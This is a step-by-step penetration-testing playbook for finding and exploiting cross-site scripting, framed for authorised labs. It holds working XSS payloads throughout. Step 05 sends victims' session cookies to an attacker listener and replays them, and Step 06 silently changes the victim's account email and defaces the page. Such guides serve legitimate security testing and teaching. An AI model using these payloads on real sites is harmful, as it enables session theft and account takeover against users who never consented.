> **Purpose:** cross-site scripting turns your input into someone else's browser executing your JavaScript. The bug is easy to find and easy to report badly, so the job is to prove execution in a specific context and then show impact — a stolen session, a changed page, or an action taken as the victim. Reflected, stored, and DOM XSS fail in different places; test all three.

## Detect XSS

### Step 01 — Find the reflection

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>?q=canary1337" | grep -n "canary1337"
curl -sS "http://<TARGET_IP>/<PATH>?q=%3Cb%3Ecanary1337%3C%2Fb%3E" | grep -n "canary1337"
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "name=canary1337&comment=test" | grep -n "canary1337"
```

**Look for:** the canary echoed into the HTML, an attribute, a JavaScript block, or a JSON response.
**Decision:** the canary appears unencoded → Step 02. It appears HTML-encoded → try an attribute or JavaScript context anyway; entity encoding is not enough inside a script. It never appears → the value may be stored and shown elsewhere.
**Next:** Step 02.
**Common mistake:** testing only the visible query string. Check headers (`User-Agent`, `Referer`), cookies, hidden form fields, and JSON bodies too.
**Evidence:** the request, the response line containing the canary, and the surrounding markup.

### Step 02 — Test the execution context

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```text
canary1337<script>alert(1)</script>
"><script>alert(1)</script>
'><script>alert(1)</script>
</title><script>alert(1)</script>
javascript:alert(1)
```

```bash
curl -sS "http://<TARGET_IP>/<PATH>?q=%22%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E"
curl -sS "http://<TARGET_IP>/<PATH>?q=%27%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E"
```

**Look for:** a dialog in a real browser, or a payload that closes the existing tag and opens a script tag in the response.
**Decision:** execution confirmed → Step 03 (stored) or Step 04 (DOM). Only markup injected but no execution → the context is wrong; inspect whether you are inside an attribute, a string, or a comment.
**Next:** Step 03 or Step 04.
**Common mistake:** trusting `curl` output as proof of execution. Only a browser dialog, a callback, or a DOM change proves JavaScript ran.
**Evidence:** a screenshot of the dialog with the URL bar visible, or the callback hit.

### Step 03 — Confirm stored XSS

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -d "name=<script>alert(1)</script>&comment=stored-test"
curl -sS "http://<TARGET_IP>/<PATH>" | grep -n "alert(1)"
```

**Look for:** the payload stored and served back on a later request, especially on a page an administrator will open.
**Decision:** it persists and executes on reload → Step 05 for impact. It only reflects once → that is reflected XSS; keep it but do not call it stored.
**Next:** Step 05.
**Common mistake:** leaving a stored payload on a shared target. Record it, then remove or ask the owner to remove it.
**Evidence:** the create request, the page that serves it, and the browser execution.

### Step 04 — Confirm DOM XSS

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>" | grep -nE "innerHTML|document\.write|eval\(|location\.hash|location\.search"
curl -sS "http://<TARGET_IP>/<PATH>#<img src=x onerror=alert(1)>"
```

**Look for:** a sink (`innerHTML`, `document.write`, `eval`, `srcdoc`) fed by `location.hash`, `location.search`, or `postMessage`.
**Decision:** the payload fires without a server round trip → DOM XSS; the server never sees it, so a WAF will not help. Nothing fires → the sink is safe or sanitising.
**Next:** Step 05.
**Common mistake:** sending the DOM payload as a query parameter. If the sink reads `location.hash`, the payload must be after `#`.
**Evidence:** the source line, the sink, and the browser execution with the URL.

## Exploit

### Step 05 — Steal the session cookie

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the cookie is not `HttpOnly`, and you can reach the target from your listener. This is an attack on a real user session; only run it on an authorised lab.

```bash
mkdir -p /tmp/xss && cd /tmp/xss
python3 -m http.server 80
```

```text
<script>new Image().src="http://<ATTACKER_IP>/c="+document.cookie;</script>
<script>fetch("http://<ATTACKER_IP>/c="+encodeURIComponent(document.cookie))</script>
```

```bash
curl -sS -b "PHPSESSID=<COOKIE_VALUE>" "http://<TARGET_IP>/<PATH>"
```

**Look for:** a GET request in the listener log containing the victim's cookie, then an authenticated page when you replay it.
**Decision:** the cookie replays as the victim → Step 06 for impact. The cookie is `HttpOnly` → it will not be readable; use a different impact (CSRF-style action, credential phishing).
**Next:** Step 06.
**Common mistake:** using a payload that breaks on a quote or a slash. Test the exact payload in the target context before sending it to a victim.
**Evidence:** the listener log, the cookie value (redacted), and the authenticated response.

### Step 06 — Prove impact without a session

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```text
<script>fetch("/profile",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},body:"email=attacker@example.com"})</script>
<script>document.body.innerHTML="<h1>Session expired — log in again</h1>"</script>
```

**Look for:** the victim's account changed, a form submitted, or a visible defacement on the page.
**Decision:** a state change is confirmed → that is your impact. No state change → report the execution with the context and note the `HttpOnly`/CSRF-token limits.
**Next:** evidence capture and cleanup.
**Common mistake:** claiming account takeover from an alert box. Execution alone is low impact; show what the script could do as the victim.
**Evidence:** the before/after state, the request the victim's browser made, and the screenshot.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Canary reflected unencoded | Test the context (Step 02) | Assume it executes |
| Payload persists | Stored XSS (Step 03) | Leave it on a shared host |
| No server echo, sink in JS | DOM XSS (Step 04) | Send the payload as a query string |
| `HttpOnly` cookie | Prove a state change (Step 06) | Claim cookie theft |
| Admin views the page | Session theft (Step 05) | Skip the victim-context proof |
| Encoding blocks tags | Try an attribute/JS context | Give up after one payload |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Payload shows as text | HTML-encoded output | Try an attribute or script context |
| Dialog never appears | Wrong context or CSP | Check the console and the CSP header |
| Cookie empty in listener | `HttpOnly` set | Use a different impact |
| Works in curl, not browser | Browser sanitises or blocks | Test in a real browser |
| Payload stripped | WAF or input filter | Try event handlers, encoding, or a different sink |

## Evidence

- The vulnerable parameter and the request that carries the payload.
- The exact context (HTML, attribute, JS string, DOM sink).
- A browser screenshot showing execution and the URL.
- For impact: the stolen cookie (redacted), the state change, or the defacement.
- Cleanup of any stored payload.

## References

- `man curl`.
- OWASP XSS prevention: <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- PortSwigger XSS: <https://portswigger.net/web-security/cross-site-scripting>

## Verification note

Commands and payloads were adapted from the private lotus-vault field notes and checked against the locally installed `curl` and `python3`. No browser or target was used, so every step is **Documented**. `HttpOnly`, CSP, and WAF behaviour are environment dependent; Steps 05–06 are **Conditional** and must only run against an authorised lab.
